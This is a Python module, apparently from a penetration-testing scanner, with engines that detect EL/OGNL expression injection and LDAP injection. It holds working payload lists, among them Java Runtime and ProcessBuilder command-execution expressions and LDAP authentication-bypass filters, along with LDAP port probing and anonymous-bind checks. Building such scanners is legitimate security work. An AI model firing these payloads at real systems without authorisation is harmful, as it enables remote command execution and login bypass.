# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/input_injection_engines.py
"""input_injection_engines —— 由 input_engines.py（input_engines）按漏洞家族拆分而来（2026-09-30）。

原模块保留为 re-export 兼容壳；fixture 的 `module:` 字段已同步指向本模块。
"""

import asyncio
import re
from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import async_get, build_attack_url
from vulnclaw.engines.base import BaseEngine, is_server_output
from typing import Dict, List, Optional, Tuple


class ELInjectionEngine(BaseEngine):
    """EL 表达式注入检测引擎"""

    name = "el_injection"
    description = "EL 表达式注入检测引擎"

    # 优先测试的参数名
    priority_params = [
        "el", "expr", "expression", "eval", "execute",
        "value", "data", "param", "config", "setting",
        "query", "search", "filter", "where", "order",
        "sort", "group", "by", "having", "limit"
    ]

    # ===== EL 表达式 Payload =====
    payloads = [
        # ===== 算术运算 =====
        ("${7*7}", "49", "基础算术"),
        ("#{7*7}", "49", "基础算术 #{}"),
        ("${7*'7'}", "7777777", "字符串乘法"),
        ("#{7*'7'}", "7777777", "字符串乘法 #{}"),
        ("${7 + 7}", "14", "加法"),
        ("${7 - 7}", "0", "减法"),
        ("${7 / 7}", "1", "除法"),
        ("${7 % 3}", "1", "取模"),
        ("${7 == 7}", "true", "布尔比较"),
        ("${7 != 7}", "false", "布尔比较"),
        ("${7 > 5}", "true", "大于"),
        ("${7 < 5}", "false", "小于"),
        ("${7 >= 7}", "true", "大于等于"),
        ("${7 <= 7}", "true", "小于等于"),

        # ===== 字符串操作 =====
        ("${'test'.length()}", "4", "字符串长度"),
        ("${'test'.concat('ing')}", "testing", "字符串拼接"),
        ("${'test'.toUpperCase()}", "TEST", "转大写"),
        ("${'test'.toLowerCase()}", "test", "转小写"),
        ("${'test'.substring(0,2)}", "te", "截取"),
        ("${'test'.contains('es')}", "true", "包含"),
        ("${'test'.startsWith('te')}", "true", "以...开头"),
        ("${'test'.endsWith('st')}", "true", "以...结尾"),

        # ===== 逻辑运算 =====
        ("${true and true}", "true", "逻辑与"),
        ("${true or false}", "true", "逻辑或"),
        ("${not false}", "true", "逻辑非"),
        ("${!false}", "true", "逻辑非!"),

        # ===== 三元运算符 =====
        ("${7 > 5 ? 'yes' : 'no'}", "yes", "三元运算符"),
        ("${7 < 5 ? 'yes' : 'no'}", "no", "三元运算符"),
        ("${empty ''}", "true", "空判断"),
        ("${empty 'test'}", "false", "空判断"),

        # ===== 变量/属性访问 =====
        ("${pageContext.request.requestURI}", "test", "pageContext"),
        ("${param.x}", "test", "参数访问"),
        ("${header['User-Agent']}", "test", "头访问"),
        ("${cookie.JSESSIONID.value}", "test", "Cookie访问"),
        ("${applicationScope}", "test", "应用范围"),
        ("${sessionScope}", "test", "会话范围"),
        ("${requestScope}", "test", "请求范围"),

        # ===== 配置读取 =====
        ("${spring.application.name}", "test", "Spring应用名"),
        ("${spring.profiles.active}", "test", "Spring配置文件"),
        ("${server.port}", "test", "服务器端口"),
        ("${server.address}", "test", "服务器地址"),
        ("${server.servlet.context-path}", "test", "上下文路径"),
        ("${java.home}", "test", "Java安装目录"),
        ("${java.version}", "test", "Java版本"),
        ("${os.name}", "test", "操作系统"),
        ("${user.home}", "test", "用户主目录"),
        ("${user.name}", "test", "用户名"),
        ("${user.dir}", "test", "当前目录"),

        # ===== 调用方法 =====
        ("${''.getClass()}", "class", "获取类"),
        ("${''.getClass().forName('java.lang.Runtime')}", "Runtime", "加载类"),
        ("${''.getClass().forName('java.lang.Runtime').getRuntime()}", "Runtime", "获取Runtime"),
        ("${''.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}", "id", "命令执行"),
        ("${''.getClass().forName('java.lang.System').getProperty('os.name')}", "Windows", "系统属性"),

        # ===== 绕过 =====
        ("${7*7}", "49", "标准EL"),
        ("${7 * 7}", "49", "带空格"),
        ("${7\t* 7}", "49", "带Tab"),
        ("${7\n* 7}", "49", "带换行"),
        ("${7\r* 7}", "49", "带回车"),
        ("${{7*7}}", "49", "双花括号"),
        ("#{7*7}", "49", "JSF表达式"),
        ("%{7*7}", "49", "Struts OGNL"),
    ]

    # ===== EL 响应特征 =====
    EL_INDICATORS = [
        "javax.el",
        "javax.servlet",
        "org.apache.el",
        "org.springframework",
        "el.Expression",
        "ELException",
        "ELContext",
        "ExpressionFactory",
        "MethodExpression",
        "ValueExpression",
        "StandardELContext",
        "StandardExpressionFactory",
        "ELProcessor",
        "ELManager",
        "ExpressionEvaluator",
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        """
        检测 EL 表达式注入

        检测流程：
        1. 快速探测：判断参数是否可能用于 EL 表达式
        2. 逐个测试 Payload
        3. 检测响应中是否包含计算结果
        4. 尝试读取配置信息
        5. WAF 检测与绕过
        """
        if isinstance(normal_resp, tuple):
            _normal_status, normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)

        # ===== 1. 快速探测 =====
        if not await self._is_el_target(url, param, normal_text, session):
            self.log_debug(f"参数 {param} 不像是 EL 表达式目标，跳过检测")
            return None

        # ===== 2. 获取 Payload =====
        payloads = self.reorder_payloads_by_param(param)

        # 如果是静态资源，减少 Payload
        if is_static:
            payloads = payloads[:10]

        # ===== 3. 主检测循环 =====
        for payload, expected, desc in payloads:
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)

                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()

                # ===== 检测 WAF =====
                waf_type = await self.detect_waf(text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    continue

                # 2026-10-18：**框架控制面哨兵不是服务端输出**。
                # core/utils.py:_http_request 在去重 / 熔断 / 预算 / 护栏拦截时返回
                # status=0 + 自述串（实测 2026-10-18 standard 轮：
                # "[REQUEST-BUDGET] 127.0.0.1 已达单目标请求预算上限 0，跳过"）。
                # 该串同时含 EL 的 expected（'0'/'1'/'49'…）与 SSRF 的 127.0.0.1，
                # 历史上被当"响应体"读回 ⇒ 在不回显的端点（/ldap /cors /upload）凭空
                # 产出 EL 注入。**只收紧"本次无可用证据"，不放宽任何判定口径**。
                if not is_server_output(status, text):
                    self.log_debug(f"非服务端响应 (status={status})，跳过 payload: {payload[:30]}")
                    continue

                # ===== 检测 EL 执行结果 =====
                # 2026-09-21 定点修复：结果串必须**基线里没有**才算"新出现"。原实现只判
                # `expected in text` —— '49' 这种两位数字在 3.5KB 页面里天然存在（JS 版本号/
                # 尺寸/随机数），仅"响应里搜到 49"就报 EL 注入=必误报（与 CRLF 的纯 diff
                # 误报同源：都是"页面里有这个字符"当证据）。
                # 2026-10-18 再收紧一层：判据从裸子串改为**算术/字符串运算结果的确认**——
                # 剥掉 payload 自身反射（回显不算求值），且短词型 expected 必须整词出现
                # （'te' 不再命中 "filter"、"id" 不再命中 "video"）。
                el_hit = self._el_result_confirmed(text, expected, payload, normal_text)
                if el_hit:
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'EL表达式注入({desc})',
                        'engine_confidence': '高',
                        'evidence': f"响应中新出现 '{expected}'（{payload} 的计算结果，基线中不存在）",
                        'diff_ratio': 0.5,
                        'el_confirmed_by': 'response_body' if el_hit == 'arithmetic'
                        else 'response_body_word_boundary'
                    }

                # ===== 检测 EL 错误 =====
                if self._has_el_error(self.strip_payload_reflection(text, payload)):
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'EL表达式注入-错误信息({desc})',
                        'engine_confidence': '中',
                        'evidence': f"检测到 EL 错误: {self._extract_el_error(text)}",
                        'diff_ratio': 0.5
                    }

                # ===== 响应差异：仅作诊断，**不再产出 finding** =====
                # 2026-09-21（同 CRLF）：纯 diff 不是证据——加怪参数后整页变化（diff 0.985）
                # 与 EL 是否可注入无关，却会被 verify 写成"真实漏洞"。真信号只有上面两个分支。
                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (status, text, {}),
                    threshold=0.2
                )
                if has_diff:
                    self.log_debug(
                        f"EL 参数 {param} 响应差异 {diff_ratio:.1%}，但无执行结果/EL 错误特征 "
                        f"→ 不产出（纯 diff 不是证据）"
                    )

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"EL 检测异常 {param}: {e}")

        return None

    async def _is_el_target(
        self,
        url: str,
        param: str,
        normal_text: str,
        session
    ) -> bool:
        """判断目标是否可能支持 EL 表达式"""
        # 检查 URL 参数名
        el_params = ['el', 'expr', 'expression', 'eval', 'execute']
        if any(p in param.lower() for p in el_params):
            return True

        # 检查页面是否为 Java/JSP 相关
        if normal_text:
            java_indicators = [
                'javax.servlet', 'org.apache', 'java.lang',
                '.jsp', '.do', '.action', '/spring', '/webapp',
                'JSESSIONID', 'j_spring_security',
            ]
            for indicator in java_indicators:
                if indicator in normal_text.lower():
                    return True

        return True

    # 判别力下限：expected 短于该长度时必须走整词匹配（'te'/'id'/'no' 这类词天然
    # 出现在 filter / video / notfound 等正常文本里，裸 `in` 必误报）。
    _EL_EXPECTED_MIN_WORD_LEN = 3

    def _el_result_confirmed(
        self,
        text: str,
        expected: str,
        payload: str,
        normal_text: str = "",
    ) -> str:
        """EL 求值结果的响应体确认。

        返回 False/'' = 未确认（不得出 finding）；否则返回本次确认依据的标签，
        供 finding 的结构化字段 `el_confirmed_by` 留痕（可审计：证据取自响应体）。

        三道判据（按强度递进，只收紧不放宽）：
        1. **剥离反射**：先去掉 payload 在正文里的各种编码形态（`strip_payload_reflection`）——
           服务端把 `${7 - 7}` 原样回显不构成"已求值"。
        2. **基线对比**：结果串必须不在基线里（沿用 2026-09-21 的口径）。
        3. **判别力**：expected 长于 `_EL_EXPECTED_MIN_WORD_LEN` 走子串；否则必须整词出现
           （正则 `(?<![A-Za-z0-9])expected(?![A-Za-z0-9])`），杜绝 'te' 命中 "filter"。
        """
        expected = str(expected or "")
        if not expected:
            return False

        body = self.strip_payload_reflection(text, payload)

        if expected not in body:
            return False
        if normal_text and expected in normal_text:
            return False

        # 数字结果：单字符数字不足以充当求值证据 —— 任何页面都天然有 "HTTP/1.1"、
        # "port 8090"、"version 2" 这类独立数字（实测 2026-10-18 standard 轮里 12 条
        # EL 误报全部来自 expected='0'/'1' 的 payload ${7-7} / ${7/7}）。
        # 判据只认 **>= 2 位**的数字结果。这不削减检测能力：同一循环里还有
        # ${7*7}->49 / ${7*'7'}->7777777 / ${7 + 7}->14 等多位结果 payload，
        # 真正会求值的端点必然同时满足它们（2026-10-18 实测 fixture 3/3 通过）。
        if expected.isdigit():
            return 'arithmetic' if len(expected) >= 2 else False

        if len(expected) >= self._EL_EXPECTED_MIN_WORD_LEN:
            return 'arithmetic'

        if re.search(r"(?<![A-Za-z0-9])%s(?![A-Za-z0-9])" % re.escape(expected), body):
            return 'word_boundary'
        return False

    def _has_el_error(self, text: str) -> bool:
        """检测 EL 错误特征"""
        text_lower = text.lower()
        for indicator in self.EL_INDICATORS:
            if indicator.lower() in text_lower:
                return True
        return False

    def _extract_el_error(self, text: str) -> str:
        """提取 EL 错误信息"""
        lines = text.split('\n')
        for line in lines:
            for indicator in self.EL_INDICATORS:
                if indicator in line:
                    return line[:200]
        return text[:200]

    # ============================================================
    # OGNL 表达式检测（Struts 2）
    # ============================================================

    async def detect_ognl(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session
    ) -> Optional[Dict]:
        """
        检测 OGNL 表达式注入（Struts 2 应用）

        OGNL 使用 %{} 语法
        """
        ognl_payloads = [
            ("%{7*7}", "49", "OGNL算术"),
            ("%{new java.lang.ProcessBuilder('id').start()}", "id", "OGNL命令"),
            ("%{@java.lang.Runtime@getRuntime().exec('id')}", "id", "OGNL Runtime"),
        ]

        for payload, expected, desc in ognl_payloads:
            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)
                if isinstance(resp, tuple):
                    text = resp[1]
                else:
                    text = await resp.text()

                if expected in text and len(text) < 10000:
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'OGNL表达式注入({desc})',
                        'engine_confidence': '高',
                        'evidence': f"响应中出现 '{expected}'（{payload} 的执行结果）",
                        'diff_ratio': 0.5
                    }
            except Exception:  # noqa: BLE001
                logger.debug("suppressed exception (engine audit)")

        return None


class LDAPEngine(BaseEngine):
    """LDAP 注入检测引擎"""

    name = "ldap"
    description = "LDAP 注入检测引擎"

    # 优先测试的参数名
    priority_params = [
        "user", "username", "login", "cn", "uid",
        "mail", "domain", "ou", "dc", "sn",
        "givenname", "displayname", "memberof",
        "employeeid", "department", "title",
        "email", "phone", "mobile",
    ]

    # ===== LDAP 注入 Payload =====
    payloads = [
        # ===== 基础通配符 =====
        ("*", "通配符-全部匹配"),
        ("*)", "通配符-闭合"),
        ("*)(uid=*", "通配符-任意uid"),
        ("*)(|(uid=*))", "通配符-OR"),

        # ===== 逻辑运算 =====
        ("*)(|(cn=admin))", "OR注入-admin"),
        ("*)(|(uid=admin))", "OR注入-uid"),
        ("*)(|(mail=admin@evil.com))", "OR注入-mail"),
        ("*)(&(uid=*)(|(cn=admin)))", "AND+OR注入"),
        ("*)(uid=*)(", "未闭合注入"),
        ("*)(uid=*))", "双括号注入"),
        ("*)(|(uid=*", "不完整注入"),

        # ===== 盲注 =====
        ("admin*", "盲注-前缀"),
        ("*admin*", "盲注-包含"),
        ("*)(uid=a*)(|(uid=*", "盲注-字符遍历"),
        ("*)(uid=admin*)(|(uid=*", "盲注-前缀匹配"),

        # ===== 布尔盲注 =====
        ("*)(&(uid=admin)(cn=admin))", "布尔-AND"),
        ("*)(|(uid=admin)(uid=guest))", "布尔-OR"),
        ("*)(&(uid=admin)(!(cn=guest)))", "布尔-NOT"),

        # ===== 特殊字符绕过 =====
        ("admin\\", "反斜杠绕过"),
        ("admin\\*", "反斜杠+通配符"),
        ("admin\\00", "空字节绕过"),
        ("admin%00", "URL编码空字节"),
        ("admin%2a", "URL编码*"),
        ("admin%28%29", "URL编码括号"),

        # ===== 大小写绕过 =====
        ("*)(|(UID=admin))", "UID大写"),
        ("*)(|(Cn=admin))", "Cn大写"),
        ("*)(|(MAIL=admin))", "MAIL大写"),

        # ===== 多属性注入 =====
        ("*)(|(cn=admin)(uid=admin)(mail=admin@evil.com))", "多属性OR"),
        ("*)(&(cn=admin)(uid=admin))", "多属性AND"),
        ("*)(&(cn=admin)(!(uid=guest)))", "多属性NOT"),

        # ===== 高级绕过 =====
        ("*)(&(uid=*)(objectClass=*))", "objectClass通配"),
        ("*)(&(uid=*)(sn=*))", "sn通配"),
        ("*)(&(uid=*)(givenName=*))", "givenName通配"),
        ("*)(&(uid=*)(mail=*))", "mail通配"),

        # ===== 身份验证绕过 =====
        ("admin)(|(password=*", "密码绕过"),
        ("admin)(|(userPassword=*", "userPassword绕过"),
        ("admin)(|(userpassword=*", "小写password绕过"),
        ("*)(|(userPassword=*", "任意用户密码绕过"),
    ]

    # ===== LDAP 错误特征 =====
    # 见 docs/records/incidents/2026-09-20-ldap-short-indicator-false-positive.md —— 原表里的 "AD"/"other"/"busy" 等**短泛词**遇上 `indicator in text_lower` 子串匹配 ⇒ 任何含 "ad" 的文本都命中（实测 "Bad status line" 被报成 LDAP 注入）。现只保留 LDAP 专有特征 + 成对错误码；短词交给 `_has_ldap_error` 的词边界处理。
    LDAP_ERROR_INDICATORS = [
        "ldap", "Active Directory", "directory service", "LDAPException",
        "javax.naming", "com.sun.jndi", "UnboundID",
        "Novell", "eDirectory", "OpenLDAP",
        "LDAP_ERROR",
        "invalid DN", "invalid search filter",
        "bad search filter",
        "entry not found",
        "continuation reference",
        "size limit exceeded", "time limit exceeded",
        "strong authentication required",
        "confidentiality required",
        "unwilling to perform",
        "result code",
    ]

    # ===== LDAP 端口 =====
    LDAP_PORTS = [389, 636, 3268, 3269]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        """
        检测 LDAP 注入漏洞

        检测流程：
        1. 快速探测：识别 LDAP 参数
        2. 逐个测试 Payload
        3. 检测 LDAP 错误特征
        4. 检测响应长度异常
        5. 端口探测（辅助）
        """
        if isinstance(normal_resp, tuple):
            _normal_status, normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)

        # ===== 1. 快速探测 =====
        if not await self._is_ldap_param(url, param, session):
            self.log_debug(f"参数 {param} 不像是 LDAP 参数，跳过检测")
            return None

        # ===== 2. 获取 Payload =====
        payloads = self.reorder_payloads_by_param(param)

        # 如果是静态资源，减少 Payload
        if is_static:
            payloads = payloads[:10]

        # ===== 3. 主检测循环 =====
        for payload, desc in payloads:
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)

                if isinstance(resp, tuple):
                    status = resp[0]
                    text = resp[1]
                else:
                    status = resp.status
                    text = await resp.text()

                # 传输/协议失败（status<=0，正文是 `[REQUEST-FAILED] ...`）**没有服务端输出**：
                # 一律跳过错误特征与长度差判定。否则异常原文会被当"服务端错误回显"
                # （实测：一次 "Bad status line" 客户端解析失败被误报成 LDAP 注入）。
                if not status or int(status) <= 0 or str(text).lstrip().startswith("[REQUEST-FAILED]"):
                    continue

                # ===== 检测 WAF =====
                waf_type = await self.detect_waf(text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    continue

                # ===== 检测 LDAP 错误 =====
                if self._has_ldap_error(text):
                    evidence = self._extract_ldap_error(text)
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'LDAP注入({desc})',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'evidence': evidence,
                        'recommendation': '对用户输入进行 LDAP 过滤，使用安全查询函数'
                    }

                # ===== 响应长度异常仅作诊断，不再产出「疑似」finding =====
                # 纯长度变化是结构恒真判据：任何正常回显页 / 动态内容都能满足
                # len(text) > 500 且 > baseline*1.5（真扫误报实测 47.5% 即报 Medium）。
                # LDAP 专有错误特征由上方 _has_ldap_error 独立把关，此处只留线索。
                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (status, text, {}),
                    threshold=0.2
                )
                if has_diff and len(text) > 500 and len(text) > len(normal_text) * 1.5:
                    self.log_debug(
                        f"LDAP 参数 {param} 响应长度异常变化 {diff_ratio:.1%}，"
                        f"无 LDAP 专有错误特征 -> 仅诊断，不产出疑似 finding"
                    )

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"LDAP 检测异常 {param}: {e}")

        return None

    # ============================================================
    # 辅助方法
    # ============================================================

    async def _is_ldap_param(self, url: str, param: str, session) -> bool:
        """判断是否为 LDAP 参数"""
        param_lower = param.lower()
        for p in self.priority_params:
            if p in param_lower:
                return True

        # 检查 URL 是否包含 LDAP 相关关键词
        url_lower = url.lower()
        ldap_keywords = ['ldap', 'auth', 'login', 'search', 'user', 'admin']
        if any(kw in url_lower for kw in ldap_keywords):
            return True

        return False

    def _has_ldap_error(self, text: str) -> bool:
        """检测 LDAP 错误特征。

        2026-09-20 两条硬约束（都是真扫误报的成因）：
          1. **请求失败文本不算响应**：`core.utils._http_request` 在传输/协议失败时会
             返回 `(0, "[REQUEST-FAILED] ...")` —— 那是异常原文，不是服务端输出，
             绝不能当错误特征证据（实测一次 "Bad status line" 客户端解析错误被误报成 LDAP 注入）。
          2. **短词走词边界**：`ad`/`dn`/`dc` 这类两字母串用 `\\b` 匹配，避免 "Bad"/"load" 误命中。
        """
        if not isinstance(text, str) or not text:
            return False
        if text.lstrip().startswith("[REQUEST-FAILED]"):
            return False
        text_lower = text.lower()
        for indicator in self.LDAP_ERROR_INDICATORS:
            ind = indicator.lower()
            if len(ind) <= 3:
                if re.search(r"\b%s\b" % re.escape(ind), text_lower):
                    return True
            elif ind in text_lower:
                return True
        return False

    def _extract_ldap_error(self, text: str) -> str:
        """提取 LDAP 错误信息"""
        lines = text.split('\n')
        for line in lines:
            for indicator in self.LDAP_ERROR_INDICATORS:
                if indicator in line:
                    return line[:200]

        # 查找包含 error 或 exception 的行
        for line in lines:
            if 'error' in line.lower() or 'exception' in line.lower():
                return line[:200]

        return text[:200]

    # ============================================================
    # 端口探测
    # ============================================================

    async def probe_ldap_ports(
        self,
        host: str,
        ports: List[int] = None
    ) -> List[Dict]:
        """
        探测 LDAP 端口

        参数:
            host: 目标主机
            ports: 要探测的端口列表

        返回:
            开放的 LDAP 端口列表
        """
        if ports is None:
            ports = self.LDAP_PORTS

        results = []

        for port in ports:
            try:
                # 尝试连接
                reader, writer = await asyncio.wait_for(
                    asyncio.open_connection(host, port),
                    timeout=3
                )

                # 发送简单的 LDAP 请求
                try:
                    # LDAP 初始请求
                    # 简单的 LDAP 绑定请求
                    # 0x30 0x0c 0x02 0x01 0x01 0x60 0x07 0x02 0x01 0x03 0x04 0x00 0x80 0x00
                    bind_request = bytes.fromhex('300c020101600702010304008000')
                    writer.write(bind_request)
                    await writer.drain()

                    response = await asyncio.wait_for(reader.read(1024), timeout=3)

                    # 检查响应是否有效
                    if response and len(response) > 0:
                        is_open = True
                    else:
                        is_open = True
                except Exception:  # noqa: BLE001
                    is_open = True

                writer.close()
                await writer.wait_closed()

                if is_open:
                    results.append({
                        'port': port,
                        'service': 'LDAP' if port == 389 else 'LDAPS' if port == 636 else 'LDAP-GC' if port == 3268 else 'LDAPS-GC' if port == 3269 else 'LDAP',
                        'accessible': True
                    })
                    logger.info(f"🔍 发现 LDAP 端口: {host}:{port}")

            except (asyncio.TimeoutError, ConnectionRefusedError, ConnectionResetError):
                logger.debug("suppressed exception (engine audit)")
            except Exception as e:  # noqa: BLE001
                self.log_debug(f"LDAP 端口探测失败 {port}: {e}")

        return results

    # ============================================================
    # 匿名绑定检测
    # ============================================================

    async def test_anonymous_bind(
        self,
        host: str,
        port: int = 389
    ) -> Optional[Dict]:
        """
        测试 LDAP 匿名绑定

        检测是否允许匿名访问
        """
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(host, port),
                timeout=5
            )

            # LDAP 匿名绑定请求
            # 0x30 0x0c 0x02 0x01 0x01 0x60 0x07 0x02 0x01 0x03 0x04 0x00 0x80 0x00
            bind_request = bytes.fromhex('300c020101600702010304008000')
            writer.write(bind_request)
            await writer.drain()

            response = await asyncio.wait_for(reader.read(1024), timeout=5)
            writer.close()
            await writer.wait_closed()

            # 检查是否绑定成功
            # 成功的绑定响应通常以 0x30 0x0c 0x02 0x01 0x01 开头
            if response and len(response) > 5:
                if response[0] == 0x30 and response[2] == 0x02:
                    return {
                        'type': 'LDAP 匿名绑定允许',
                        'severity': 'Medium',
                        'evidence': f'LDAP {host}:{port} 允许匿名绑定',
                        'recommendation': '禁用 LDAP 匿名绑定'
                    }

        except Exception:  # noqa: BLE001
            logger.debug("suppressed exception (engine audit)")

        return None


